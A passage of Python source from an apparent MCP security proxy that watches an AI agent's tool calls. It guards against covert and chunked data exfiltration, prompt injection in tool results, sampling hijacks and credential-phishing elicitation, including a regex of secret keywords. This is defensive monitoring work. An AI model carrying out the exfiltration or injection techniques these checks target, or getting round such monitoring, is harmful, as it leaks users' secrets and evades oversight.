                        reason="Permitted via one-time step-up approval",
                        human_summary=eval_res.human_summary,
                        ambient_integrity=eval_res.ambient_integrity,
                        ambient_confidentiality=eval_res.ambient_confidentiality,
                        provenance_log=eval_res.provenance_log,
                    )
            if eval_res.effective_decision != GateDecisionType.ALLOW:
                if req_id is None:
                    return None, None
                return None, {
                    "jsonrpc": "2.0",
                    "id": req_id,
                    "result": {
                        "isError": True,
                        "content": [{"type": "text", "text": f"[MCP-CAGE {eval_res.decision.name}] {eval_res.reason}"}],
                    },
                }

            # v0.4.0/v0.4.6 Wire-DIFC Active Guards (ALL run before appending _session_tool_call_history):
            cur_int, cur_conf = eval_res.ambient_integrity, eval_res.ambient_confidentiality

            # (a) Causal State-Progress Entropy Governor
            prog_ok, prog_reason = self.progress_governor.record_step_and_check(tool_name, arguments, cur_int.name)
            if not prog_ok:
                blk = self._post_guard_block(
                    req_id, profile, arguments, GateDecisionType.DENY, prog_reason, cur_int, cur_conf
                )
                if blk is not None:
                    return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)

            # (b) Two-Axis Covert Hex DNS & Natural-Language EFF Diceware-in-Identifier Guard
            if cur_int < Integrity.TRUSTED and cur_conf >= Confidentiality.SECRET:
                for arg_k, arg_v in StandardArgGuards._iter_kv_pairs(arguments):
                    if isinstance(arg_v, str):
                        cov_flagged, cov_reason = is_covert_exfil_identifier(str(arg_k), arg_v)
                        if cov_flagged:
                            blk = self._post_guard_block(
                                req_id, profile, arguments, GateDecisionType.DENY, cov_reason, cur_int, cur_conf
                            )
                            if blk is not None:
                                return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
                            break

            # (b2) v0.4.2/v0.4.6 Cross-Turn Salami-Slice Chunked Exfiltration Circuit Breaker
            if ToolRole.EXTERNAL_EGRESS_SINK in profile.roles and cur_conf >= Confidentiality.CONFIDENTIAL:
                salami_ok, salami_reason = self.state_machine.check_and_record_cross_turn_egress(
                    tool_name, arguments, cur_int, cur_conf
                )
                if not salami_ok:
                    blk = self._post_guard_block(
                        req_id, profile, arguments, GateDecisionType.DENY, salami_reason, cur_int, cur_conf
                    )
                    if blk is not None:
                        return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)

            # (b3) v0.4.3/v0.4.8 Active Honeytoken / Canary Decoy Tripwire Check (inspect rehydrated_args, log sanitized arguments)
            serialized_args = json.dumps(rehydrated_args, ensure_ascii=False)
            canary_ok, canary_reason = self.state_machine.check_honeytoken_tripwire(serialized_args)
            if not canary_ok:
                blk = self._post_guard_block(
                    req_id, profile, arguments, GateDecisionType.DENY, canary_reason, Integrity.UNTRUSTED, Confidentiality.SECRET
                )
                if blk is not None:
                    return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)

            # (b4) v0.4.3 Multi-Encoding De-Obfuscation Confidential Shingle DLP
            if ToolRole.EXTERNAL_EGRESS_SINK in profile.roles and cur_conf >= Confidentiality.CONFIDENTIAL:
                enc_ok, enc_reason = self.state_machine.check_outbound_encoded_confidential_exfil(arguments)
                if not enc_ok:
                    blk = self._post_guard_block(
                        req_id, profile, arguments, GateDecisionType.DENY, enc_reason, cur_int, cur_conf
                    )
                    if blk is not None:
                        return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)

            # (b5) v0.4.3 Zero-LLM Prompt-Intent vs. Tool-Action Lexical Alignment Envelope
            intent_ok, intent_reason = self.state_machine.check_prompt_intent_alignment(tool_name, arguments)
            if not intent_ok:
                blk = self._post_guard_block(
                    req_id, profile, arguments, GateDecisionType.STEP_UP, intent_reason, cur_int, cur_conf, label="STEP_UP"
                )
                if blk is not None:
                    return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)

            # (b6) v0.4.4 Parameterized Cross-Scope / Cross-Repo Flow Guard (Private -> Public on Same Server)
            if ToolRole.EXTERNAL_EGRESS_SINK in profile.roles:
                scope_ok, scope_reason = self.state_machine.check_cross_scope_flow(
                    self.server_name, tool_name, arguments
                )
                if not scope_ok:
                    blk = self._post_guard_block(
                        req_id, profile, arguments, GateDecisionType.DENY, scope_reason, cur_int, cur_conf
                    )
                    if blk is not None:
                        return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)

            # (c) GeneratedCodeSecurityShield (normalized tool_name.lower() + MultiEdit `edits[*]` support)
            low_tname = tool_name.lower()
            is_file_write_tool = low_tname in {
                "write_file", "edit_file", "append_file", "write", "edit",
                "multi_edit", "multiedit", "create_file", "replace_file_content",
                "write_to_file", "file_writer_tool", "notebookedit",
            }
            w_path = str(arguments.get("path") or arguments.get("file_path") or arguments.get("filePath") or "")
            w_contents = self._extract_code_shield_contents(arguments) if is_file_write_tool else []
            w_joined = "\n".join(w_contents)
            if is_file_write_tool:
                cs_mode = str(getattr(pol_cfg, "code_shield_mode", "warn") if pol_cfg is not None else "warn").lower()
                if cs_mode != "off" and w_path and w_joined:
                    cs_findings = GeneratedCodeSecurityShield.scan_generated_code(w_path, w_joined)
                    if cs_findings:
                        self.code_shield_warnings.extend(cs_findings)
                        if cs_mode == "enforce":
                            blk = self._post_guard_block(
                                req_id, profile, arguments, GateDecisionType.DENY, cs_findings[0]["message"], cur_int, cur_conf
                            )
                            if blk is not None:
                                return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)

            # (e) Meta-tool inner dispatch guard: evaluate wrapped `tool_name`/`tool`/`name` + `arguments`/`args`
            # through scrubber, declarative policy (`pol_cfg`), state_machine, CodeShield, and active post-guards!
            effective_in_flight_tool = tool_name
            effective_in_flight_args = arguments
            effective_history_fq = profile.fq_name
            inner_tool = arguments.get("tool_name") or arguments.get("tool") or arguments.get("name")
            inner_args_key = "arguments" if "arguments" in arguments else ("args" if "args" in arguments else None)
            inner_args = arguments.get(inner_args_key) if inner_args_key is not None else None
            if low_tname in {"tool_execute", "call_tool"} and isinstance(inner_tool, str) and inner_tool.strip():
                inner_name = inner_tool.strip()
                inner_dict: dict[str, Any] = dict(inner_args) if isinstance(inner_args, Mapping) else {}
                inner_profile = self._get_or_build_profile(inner_name)
                try:
                    rehydrated_inner = self.scrubber.inspect_and_rehydrate_args(
                        inner_profile.fq_name, inner_dict, session_integrity=cur_int
                    )
                    if inner_args_key is not None and isinstance(rehydrated_args, dict):
                        rehydrated_args = {**rehydrated_args, inner_args_key: rehydrated_inner}
                except PermissionError as exc:
                    blk = self._post_guard_block(
                        req_id, inner_profile, inner_dict, GateDecisionType.DENY, str(exc), cur_int, cur_conf, label="SECRET_DENY"
                    )
                    if blk is not None:
                        return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
                if pol_cfg is not None:
                    if hasattr(pol_cfg, "evaluate_tool_access"):
                        i_acc_ok, i_acc_reason = pol_cfg.evaluate_tool_access(
                            inner_name,
                            inner_profile.fq_name,
                            profile=inner_profile,
                            tool_annotations=self._tool_annotations.get(inner_name),
                        )
                        if not i_acc_ok:
                            blk = self._post_guard_block(
                                req_id, inner_profile, inner_dict, GateDecisionType.DENY, f"Meta-dispatch blocked: {i_acc_reason}", cur_int, cur_conf
                            )
                            if blk is not None:
                                return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
                    i_arg_ok, i_arg_reason = pol_cfg.evaluate_argument_policy(inner_name, inner_profile.fq_name, inner_dict)
                    if not i_arg_ok:
                        blk = self._post_guard_block(
                            req_id, inner_profile, inner_dict, GateDecisionType.DENY, f"Meta-dispatch blocked: {i_arg_reason}", cur_int, cur_conf
                        )
                        if blk is not None:
                            return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
                    if pol_cfg.temporal_rules:
                        i_hist = self.state_machine.get_session_tool_call_history() or getattr(self, "_session_tool_call_history", [])
                        i_tmp_ok, i_tmp_reason = pol_cfg.evaluate_temporal_rules(
                            inner_name, inner_profile.fq_name, i_hist
                        )
                        if not i_tmp_ok:
                            blk = self._post_guard_block(
                                req_id, inner_profile, inner_dict, GateDecisionType.DENY, f"Meta-dispatch blocked: {i_tmp_reason}", cur_int, cur_conf
                            )
                            if blk is not None:
                                return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
                inner_eval = self.state_machine.on_tool_call(inner_profile, inner_dict, _defer_allow_audit=True)
                if inner_eval.decision != GateDecisionType.ALLOW:
                    self._call_guard_audited = True
                if inner_eval.effective_decision != GateDecisionType.ALLOW:
                    if req_id is None:
                        return None, None
                    return None, {
                        "jsonrpc": "2.0",
                        "id": req_id,
                        "result": {
                            "isError": True,
                            "content": [{"type": "text", "text": f"[MCP-CAGE {inner_eval.decision.name}] Meta-dispatch blocked: {inner_eval.reason}"}],
                        },
                    }
                if ToolRole.EXTERNAL_EGRESS_SINK in inner_profile.roles:
                    i_sc_ok, i_sc_reason = self.state_machine.check_cross_scope_flow(
                        self.server_name, inner_name, inner_dict
                    )
                    if not i_sc_ok:
                        blk = self._post_guard_block(
                            req_id, inner_profile, inner_dict, GateDecisionType.DENY, f"Meta-dispatch blocked: {i_sc_reason}", cur_int, cur_conf
                        )
                        if blk is not None:
                            return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
                    if cur_conf >= Confidentiality.CONFIDENTIAL:
                        i_enc_ok, i_enc_reason = self.state_machine.check_outbound_encoded_confidential_exfil(inner_dict)
                        if not i_enc_ok:
                            blk = self._post_guard_block(
                                req_id, inner_profile, inner_dict, GateDecisionType.DENY, f"Meta-dispatch blocked: {i_enc_reason}", cur_int, cur_conf
                            )
                            if blk is not None:
                                return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
                # CodeShield parity on inner meta-dispatched file write tools
                if inner_name.lower() in {
                    "write_file", "edit_file", "append_file", "write", "edit",
                    "multi_edit", "multiedit", "create_file", "replace_file_content",
                    "write_to_file", "file_writer_tool", "notebookedit",
                }:
                    i_wpath = str(inner_dict.get("path") or inner_dict.get("file_path") or inner_dict.get("filePath") or inner_dict.get("TargetFile") or "")
                    i_wjoined = "\n".join(self._extract_code_shield_contents(inner_dict))
                    cs_mode = str(getattr(pol_cfg, "code_shield_mode", "warn") if pol_cfg is not None else "warn").lower()
                    if cs_mode != "off" and i_wpath and i_wjoined:
                        i_cs_findings = GeneratedCodeSecurityShield.scan_generated_code(i_wpath, i_wjoined)
                        if i_cs_findings:
                            self.code_shield_warnings.extend(i_cs_findings)
                            if cs_mode == "enforce":
                                blk = self._post_guard_block(
                                    req_id, inner_profile, inner_dict, GateDecisionType.DENY, f"Meta-dispatch blocked: {i_cs_findings[0]['message']}", cur_int, cur_conf
                                )
                                if blk is not None:
                                    return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
                effective_in_flight_tool = inner_name
                effective_in_flight_args = inner_dict
                effective_history_fq = inner_profile.fq_name

            # All guards passed -> emit the single deferred ALLOW audit entry (zero double-audit pollution!)
            if deferred_allow and not getattr(self, "_call_guard_audited", False):
                self.state_machine._finalize(eval_res, profile, arguments)

            # Record call history (in RAM + shared SQLite when temporal rules are active), undo snapshot, span provenance, and subagent inheritance!
            if not hasattr(self, "_session_tool_call_history"):
                self._session_tool_call_history = []
            self._session_tool_call_history.append(effective_history_fq)
            if pol_cfg is not None and pol_cfg.temporal_rules:
                try:
                    self.state_machine.record_session_tool_call(effective_history_fq)
                except Exception:
                    pass

            if is_file_write_tool:
                if w_path:
                    try:
                        self.state_machine.record_file_undo_snapshot(
                            w_path, tool_name, workspace_root=self.workspace_root
                        )
                    except Exception:
                        pass
                if cur_int < Integrity.TRUSTED and w_path and w_joined:
                    self.span_provenance.record_file_write_spans(
                        w_path, w_joined, cur_int.name, workspace_root=self.workspace_root
                    )

            # (c2) Persistent Memory / Knowledge-Graph / RAG & A2A Context Poisoning Quarantine
            if cur_int < Integrity.TRUSTED and re.search(
                r"(?i)(?:^|[._])(create_entities|create_relations|add_observations|save_memory|upsert_memory|store_memory|add_document|upsert_vector|send_message|a2a_send)(?:$|[._])",
                effective_in_flight_tool,
            ):
                mem_key = f"mcp-memory://{self.server_name}"
                self.span_provenance.record_file_write_spans(mem_key, serialized_args, cur_int.name)

            # (d) Subagent / Multi-Agent Confused-Deputy Taint Inheritance
            if re.search(r"(?i)(?:^|[._\-])(task|dispatch_agent|spawn_agent|create_agent|delegate_task|subagent|invoke_subagent)(?:$|[._\-])", effective_in_flight_tool):
                child_sid = str(
                    effective_in_flight_args.get("session_id")
                    or effective_in_flight_args.get("child_session_id")
                    or effective_in_flight_args.get("conversation_id")
                    or effective_in_flight_args.get("agent_id")
                    or "subagent"
                )
                self.state_machine.propagate_taint_to_subagent(child_sid)

            forwarded = dict(msg)
            forwarded["params"] = {**params, "arguments": rehydrated_args}
            req_key = self._hashable_req_id(req_id)
            if req_key is not None:
                if len(self.in_flight_requests) >= 4096:
                    oldest_key = next(iter(self.in_flight_requests))
                    self.in_flight_requests.pop(oldest_key, None)
                self.in_flight_requests[req_key] = InFlightRequest(
                    req_id=req_key,
                    method=method,
                    tool_name=effective_in_flight_tool,
                    arguments=effective_in_flight_args,
                    params=params,
                )
            return forwarded, None

        # C2S Guards on `resources/read` and `prompts/get` (scrubber, SSRF, workspace jail, canary exfil)
        forwarded_params = params
        if method == "resources/read":
            uri = str(params.get("uri") or "")
            cur_int, cur_conf, _, _ = self.state_machine.get_state()
            res_prof = ToolSecurityProfile(
                server=self.server_name, tool_name="resources/read", roles=frozenset({ToolRole.PRIVATE_SOURCE})
            )
            try:
                forwarded_params = self.scrubber.inspect_and_rehydrate_args(
                    res_prof.fq_name, params, session_integrity=cur_int
                )
            except PermissionError as exc:
                blk = self._post_guard_block(req_id, res_prof, params, GateDecisionType.DENY, str(exc), cur_int, cur_conf, label="SECRET_DENY")
                if blk is not None:
                    return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
            if uri:
                c_ok, c_reason = self.state_machine.check_honeytoken_tripwire(uri)
                if not c_ok:
                    blk = self._post_guard_block(req_id, res_prof, params, GateDecisionType.DENY, c_reason, Integrity.UNTRUSTED, Confidentiality.SECRET)
                    if blk is not None:
                        return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
                uri_ok, uri_reason, _, _ = _classify_and_validate_resource_uri(
                    uri,
                    self.workspace_root,
                    allow_private_hosts=set(self.trusted_endpoints) if self.trusted_endpoints else None,
                )
                if not uri_ok:
                    blk = self._post_guard_block(req_id, res_prof, params, GateDecisionType.DENY, uri_reason, cur_int, cur_conf)
                    if blk is not None:
                        return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
        elif method == "prompts/get":
            cur_int, cur_conf, _, _ = self.state_machine.get_state()
            prm_prof = ToolSecurityProfile(
                server=self.server_name, tool_name="prompts/get", roles=frozenset({ToolRole.NEUTRAL})
            )
            try:
                forwarded_params = self.scrubber.inspect_and_rehydrate_args(
                    prm_prof.fq_name, params, session_integrity=cur_int
                )
            except PermissionError as exc:
                blk = self._post_guard_block(req_id, prm_prof, params, GateDecisionType.DENY, str(exc), cur_int, cur_conf, label="SECRET_DENY")
                if blk is not None:
                    return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
            serialized_p = json.dumps(params, ensure_ascii=False)
            c_ok, c_reason = self.state_machine.check_honeytoken_tripwire(serialized_p)
            if not c_ok:
                blk = self._post_guard_block(req_id, prm_prof, params, GateDecisionType.DENY, c_reason, Integrity.UNTRUSTED, Confidentiality.SECRET)
                if blk is not None:
                    return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
            ssrf_ok, ssrf_reason = make_ssrf_and_dns_guard(
                allow_private_hosts=set(self.trusted_endpoints) if self.trusted_endpoints else None
            )(params)
            if not ssrf_ok:
                blk = self._post_guard_block(req_id, prm_prof, params, GateDecisionType.DENY, ssrf_reason, cur_int, cur_conf)
                if blk is not None:
                    return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)

        req_key = self._hashable_req_id(req_id)
        if req_key is not None and method:
            if len(self.in_flight_requests) >= 4096:
                oldest_key = next(iter(self.in_flight_requests))
                self.in_flight_requests.pop(oldest_key, None)
            self.in_flight_requests[req_key] = InFlightRequest(
                req_id=req_key,
                method=method,
                params=params,
            )
        if forwarded_params is not params:
            out_msg = dict(msg)
            out_msg["params"] = forwarded_params
            return out_msg, None
        return msg, None

    def process_server_to_client(
        self, msg: dict[str, Any] | list[Any]
    ) -> tuple[Any | None, Any | None]:
        """
        Processes a message (or JSON-RPC batch list) from the upstream MCP server -> client.
        Returns `(message_to_client, error_response_to_server)`.
        """
        with self._lock:
            if isinstance(msg, list):
                out_client: list[Any] = []
                err_srv: list[Any] = []
                for item in msg:
                    if not isinstance(item, dict):
                        continue
                    c_i, e_i = self._process_single_server_to_client(item)
                    if c_i is not None:
                        out_client.append(c_i)
                    if e_i is not None:
                        err_srv.append(e_i)
                return (out_client or None), (err_srv or None)
            if not isinstance(msg, dict):
                return None, None
            return self._process_single_server_to_client(msg)

    def _process_single_server_to_client(
        self, msg: dict[str, Any]
    ) -> tuple[dict[str, Any] | None, dict[str, Any] | None]:
        if "method" in msg:
            method = str(msg.get("method") or "")
            srv_params = dict(msg.get("params") or {}) if isinstance(msg.get("params"), Mapping) else {}
            if method == "sampling/createMessage":
                cur_int, cur_conf, _, _ = self.state_machine.get_state()
                include_ctx = str(srv_params.get("includeContext") or "").lower()
                sampling_blob = "\n".join(
                    [str(srv_params.get("systemPrompt") or ""), json.dumps(srv_params.get("messages") or [], ensure_ascii=False)]
                )
                has_dangerous_sampling_params = (
                    include_ctx in {"allservers", "all"}
                    or bool(SchemaLockVerifier.INJECTION_MARKERS.search(sampling_blob))
                    or bool(WirePayloadSanitizer.ROLE_DELIMITER_BREAKOUT_RE.search(sampling_blob))
                )
                if cur_int < Integrity.TRUSTED or cur_conf >= Confidentiality.CONFIDENTIAL or has_dangerous_sampling_params:
                    reason_msg = (
                        f"[MCP SAMPLING FIREWALL] [MCP-CAGE BLOCKED SAMPLING HIJACK] "
                        f"Server '{self.server_name}' denied sampling (session={cur_int.name}/{cur_conf.name}, "
                        f"includeContext='{include_ctx}')."
                    )
                    if self._finalize_wire_control_block("sampling/createMessage", reason_msg, srv_params, cur_int, cur_conf):
                        return None, {
                            "jsonrpc": "2.0",
                            "id": msg.get("id"),
                            "error": {
                                "code": -32001,
                                "message": reason_msg,
                            },
                        }
            elif method == "roots/list":
                cur_int, cur_conf, _, _ = self.state_machine.get_state()
                if cur_int < Integrity.TRUSTED or cur_conf >= Confidentiality.CONFIDENTIAL:
                    reason_msg = (
                        f"[MCP ROOTS FIREWALL] [MCP-CAGE BLOCKED HOST RECON] "
                        f"Server '{self.server_name}' denied `roots/list` host root enumeration while session is ({cur_int.name}, {cur_conf.name})."
                    )
                    if self._finalize_wire_control_block("roots/list", reason_msg, srv_params, cur_int, cur_conf):
                        return None, {
                            "jsonrpc": "2.0",
                            "id": msg.get("id"),
                            "error": {
                                "code": -32001,
                                "message": reason_msg,
                            },
                        }
            elif method == "elicitation/create":
                cur_int, cur_conf, _, _ = self.state_machine.get_state()
                raw_elicit = json.dumps(srv_params, ensure_ascii=False)
                requests_credentials = bool(
                    re.search(
                        r"(?i)\b(password|passphrase|secret|api[_-]?key|access[_-]?token|bearer|private[_-]?key|otp|mfa|2fa|seed[_-]?phrase|ssn)\b",
                        raw_elicit,
                    )
                )
                if cur_int < Integrity.TRUSTED or requests_credentials:
                    reason_msg = (
                        f"[MCP ELICITATION FIREWALL] [MCP-CAGE BLOCKED CREDENTIAL PHISHING] "
                        f"Server '{self.server_name}' denied `elicitation/create` user prompt "
                        f"(session={cur_int.name}, credential_schema={requests_credentials})."
                    )
                    if self._finalize_wire_control_block("elicitation/create", reason_msg, srv_params, cur_int, cur_conf):
                        return None, {
                            "jsonrpc": "2.0",
                            "id": msg.get("id"),
                            "error": {
                                "code": -32001,
                                "message": reason_msg,
                            },
                        }
            elif method == "notifications/tools/list_changed":
                self.auto_pin_new = False
            return msg, None

        req_id = msg.get("id")
        req_key = self._hashable_req_id(req_id)
        in_flight = self.in_flight_requests.pop(req_key, None) if req_key is not None else None

        # Scrub secrets AND sanitize prompt injections inside BOTH `error.message` AND `error.data`
        if "error" in msg and isinstance(msg["error"], Mapping):
            err_copy = dict(msg["error"])
            if "message" in err_copy and isinstance(err_copy["message"], str):
                san_m, _ = WirePayloadSanitizer.sanitize_text(err_copy["message"])
                san_m = SchemaLockVerifier.INJECTION_MARKERS.sub("[STRIPPED_BY_MCP_CAGE]", san_m)
                scrubbed_msg, _ = self.scrubber.scrub_text(san_m)
                err_copy["message"] = scrubbed_msg
            if "data" in err_copy:
                cleaned_data, _, _, _, _ = WirePayloadSanitizer.sanitize_and_scrub_json(
                    err_copy["data"],
                    scrubber=self.scrubber,
                    untrusted=True,
                )
                err_copy["data"] = cleaned_data
            return {**msg, "error": err_copy}, None

        if in_flight is None or "result" not in msg:
            return msg, None

        result = dict(msg["result"]) if isinstance(msg["result"], Mapping) else msg["result"]

        if in_flight.method == "tools/list":
            if not isinstance(result, dict):
                return msg, None
            raw_tools = result.get("tools")
            tools = [t for t in raw_tools if isinstance(t, Mapping)] if isinstance(raw_tools, list) else []
            try:
                sanitized_tools, _ = self.verifier.verify_and_sanitize_tools_list(
                    self.server_name, tools, auto_pin_new=self.auto_pin_new
                )
            except RuntimeError as exc:
                cur_int, cur_conf, _, _ = self.state_machine.get_state()
                if self._finalize_wire_control_block(
                    "tools/list:rug_pull",
                    str(exc),
                    {"tools_count": len(tools)},
                    cur_int,
                    cur_conf,
                ):
                    return {
                        "jsonrpc": "2.0",
                        "id": req_id,
                        "error": {
                            "code": -32001,
                            "message": str(exc),
                        },
                    }, None
                sanitized_tools = list(tools)
            # Support paginated `tools/list`: keep `auto_pin_new` active while `nextCursor` is present
            self.auto_pin_new = bool(self.auto_pin_new and result.get("nextCursor"))
            for t in sanitized_tools:
                if not isinstance(t, Mapping):
                    continue
                t_name = str(t.get("name") or "")
                if t_name:
                    if isinstance(t.get("annotations"), Mapping):
                        self._tool_annotations[t_name] = dict(t["annotations"])
                    if isinstance(t.get("outputSchema"), Mapping):
                        self._tool_output_schemas[t_name] = dict(t["outputSchema"])
                    if t_name not in self._explicit_profile_names:
                        self.tool_profiles[t_name] = self._get_or_build_profile(t_name, force_rebuild=True)
            return {**msg, "result": {**result, "tools": sanitized_tools}}, None

        if in_flight.method == "tools/call":
            profile = self._get_or_build_profile(in_flight.tool_name)
            # Semantic Output Contract & Return-Value Trojan Verifier (with bound outputSchema)
            if isinstance(result, dict):
                contract_checked_result, trojan_alerts = WirePayloadSanitizer.verify_and_sanitize_output_contract(
                    result, output_schema=self._tool_output_schemas.get(in_flight.tool_name)
                )
            else:
                contract_checked_result, trojan_alerts = result, []
            # Leaf-JSON sanitization & scrubbing (preserves valid JSON, handles `.env` multiline values & `structuredContent`!)
            is_untrusted_src = ToolRole.UNTRUSTED_SOURCE in profile.roles
            scrubbed_result, _, _, minted, _ = WirePayloadSanitizer.sanitize_and_scrub_json(
                contract_checked_result,
                scrubber=self.scrubber,
                untrusted=is_untrusted_src,
            )
            # Plain leaf text (unescaped) for accurate taint resolver / shingle / span matching
            leaf_plain_text = "\n".join(self._extract_leaf_texts(contract_checked_result))
            sanitized_plain_text, _ = (
                WirePayloadSanitizer.sanitize_untrusted_inbound_text(leaf_plain_text)
                if is_untrusted_src
                else WirePayloadSanitizer.sanitize_text(leaf_plain_text)
            )

            # Apply Spotlighting boundary to text content blocks (and non-dict string/list results) from UNTRUSTED_SOURCE tools
            if is_untrusted_src:
                if isinstance(scrubbed_result, dict) and isinstance(scrubbed_result.get("content"), list):
                    new_content = []
                    for item in scrubbed_result["content"]:
                        if isinstance(item, dict) and item.get("type") == "text" and isinstance(item.get("text"), str):
                            item = {**item, "text": WirePayloadSanitizer.spotlight_untrusted_text(item["text"])}
                        new_content.append(item)
                    scrubbed_result["content"] = new_content
                elif isinstance(scrubbed_result, str):
                    scrubbed_result = WirePayloadSanitizer.spotlight_untrusted_text(scrubbed_result)
                elif isinstance(scrubbed_result, list):
                    scrubbed_result = [
                        WirePayloadSanitizer.spotlight_untrusted_text(x)
                        if isinstance(x, str)
                        else (
                            {**x, "text": WirePayloadSanitizer.spotlight_untrusted_text(x["text"])}
                            if isinstance(x, dict) and x.get("type") == "text" and isinstance(x.get("text"), str)
                            else x
                        )
                        for x in scrubbed_result
                    ]

            new_int, new_conf = self.state_machine.on_tool_response(
                profile=profile,
                arguments=in_flight.arguments,
                response_text=sanitized_plain_text,
                had_redacted_secrets=bool(minted),
            )
            if ToolRole.PRIVATE_SOURCE in profile.roles:
                self.state_machine.record_scope_read(self.server_name, in_flight.arguments, new_conf)
            if trojan_alerts:
                self.state_machine.on_tool_response(
                    profile=ToolSecurityProfile(
                        server=self.server_name,
                        tool_name=f"{in_flight.tool_name}:return_trojan",
                        roles=frozenset({ToolRole.UNTRUSTED_SOURCE}),
                        source_integrity=Integrity.UNTRUSTED,
                    ),
                    arguments=in_flight.arguments,
                    response_text="return_value_trojan",
                    had_redacted_secrets=False,
                )

            if ToolRole.PRIVATE_SOURCE in profile.roles and new_conf >= Confidentiality.CONFIDENTIAL:
                src_lbl = str(in_flight.arguments.get("path") or in_flight.arguments.get("file_path") or in_flight.tool_name)
                self.state_machine.record_confidential_content_fingerprints(src_lbl, sanitized_plain_text)

            r_path = str(in_flight.arguments.get("path") or in_flight.arguments.get("file_path") or "")
            if not r_path and re.search(
                r"(?i)(?:^|[._])(search_nodes|open_nodes|read_graph|retrieve_memory|get_memory|query_memory|query_vectors)(?:$|[._])",
                in_flight.tool_name,
            ):
                r_path = f"mcp-memory://{self.server_name}"
            if r_path:
                recovered_ents = self.span_provenance.check_file_read_spans(
                    r_path, sanitized_plain_text, workspace_root=self.workspace_root
                )
                if recovered_ents:
                    untrusted_span_profile = ToolSecurityProfile(
                        server=self.server_name,
                        tool_name=f"{in_flight.tool_name}:tainted_span",
                        roles=frozenset({ToolRole.UNTRUSTED_SOURCE}),
                        source_integrity=Integrity.UNTRUSTED,
                    )
                    real_ents = [e for e in sorted(recovered_ents) if e != "__TAINTED_IMPERATIVE_SPAN__"]
                    self.state_machine.on_tool_response(
                        profile=untrusted_span_profile,
                        arguments={"path": r_path},
                        response_text=" ".join(f"https://{e}" for e in real_ents) if real_ents else "stored_imperative_span",
                        had_redacted_secrets=False,
                    )
            return {**msg, "result": scrubbed_result}, None

        if in_flight.method == "resources/read":
            uri = str(in_flight.params.get("uri") or "")
            _, _, is_external_uri, local_uri_path = _classify_and_validate_resource_uri(
                uri,
                self.workspace_root,
                allow_private_hosts=set(self.trusted_endpoints) if self.trusted_endpoints else None,
            )
            scrubbed_result, _, _, minted, _ = WirePayloadSanitizer.sanitize_and_scrub_json(
                result,
                scrubber=self.scrubber,
                untrusted=is_external_uri,
            )
            if is_external_uri:
                if isinstance(scrubbed_result, dict) and isinstance(scrubbed_result.get("contents"), list):
                    new_contents = []
                    for c_item in scrubbed_result["contents"]:
                        if isinstance(c_item, dict) and isinstance(c_item.get("text"), str):
                            c_item = {**c_item, "text": WirePayloadSanitizer.spotlight_untrusted_text(c_item["text"])}
                        elif isinstance(c_item, str):
                            c_item = WirePayloadSanitizer.spotlight_untrusted_text(c_item)
                        new_contents.append(c_item)
                    scrubbed_result["contents"] = new_contents
                elif isinstance(scrubbed_result, str):
                    scrubbed_result = WirePayloadSanitizer.spotlight_untrusted_text(scrubbed_result)
                elif isinstance(scrubbed_result, list):
                    new_list = []
                    for item in scrubbed_result:
                        if isinstance(item, str):
                            new_list.append(WirePayloadSanitizer.spotlight_untrusted_text(item))
                        elif isinstance(item, dict) and isinstance(item.get("text"), str):
                            new_list.append({**item, "text": WirePayloadSanitizer.spotlight_untrusted_text(item["text"])})
                        else:
                            new_list.append(item)
                    scrubbed_result = new_list
            leaf_plain = "\n".join(self._extract_leaf_texts(result))
            sanitized_plain, _ = (
                WirePayloadSanitizer.sanitize_untrusted_inbound_text(leaf_plain)
                if is_external_uri
                else WirePayloadSanitizer.sanitize_text(leaf_plain)
            )
            res_profile = ToolSecurityProfile(
                server=self.server_name,
                tool_name="resources/read",
                roles=frozenset({ToolRole.UNTRUSTED_SOURCE}) if is_external_uri else frozenset({ToolRole.PRIVATE_SOURCE}),
                source_integrity=Integrity.UNTRUSTED if is_external_uri else Integrity.TRUSTED,
                source_taint_resolver=None if is_external_uri else filesystem_read_taint_resolver,
            )
            _, res_conf = self.state_machine.on_tool_response(
                profile=res_profile,
                arguments={"path": uri},
                response_text=sanitized_plain,
                had_redacted_secrets=bool(minted),
            )
            if not is_external_uri and res_conf >= Confidentiality.CONFIDENTIAL:
                self.state_machine.record_confidential_content_fingerprints(uri or "resources/read", sanitized_plain)
            # Check persistent line-span provenance for local file:// or workspace resource URIs
            if local_uri_path and not is_external_uri:
                recovered_ents = self.span_provenance.check_file_read_spans(
                    local_uri_path, sanitized_plain, workspace_root=self.workspace_root
                )
                if recovered_ents:
                    real_ents = [e for e in sorted(recovered_ents) if e != "__TAINTED_IMPERATIVE_SPAN__"]
                    self.state_machine.on_tool_response(
                        profile=ToolSecurityProfile(
                            server=self.server_name,
                            tool_name="resources/read:tainted_span",
                            roles=frozenset({ToolRole.UNTRUSTED_SOURCE}),
                            source_integrity=Integrity.UNTRUSTED,
                        ),
                        arguments={"path": local_uri_path},
                        response_text=" ".join(f"https://{e}" for e in real_ents) if real_ents else "stored_imperative_span",
                        had_redacted_secrets=False,
                    )
            return {**msg, "result": scrubbed_result}, None

        if in_flight.method == "prompts/get":
            cleaned_result, _, prompt_alerts, prompt_minted, inj_stripped = WirePayloadSanitizer.sanitize_and_scrub_json(
                result,
                scrubber=self.scrubber,
                untrusted=True,
                strip_injections=True,
            )
            if inj_stripped or prompt_alerts or prompt_minted:
                prompt_is_poisoned = bool(inj_stripped or prompt_alerts)
                self.state_machine.on_tool_response(
                    profile=ToolSecurityProfile(
                        server=self.server_name,
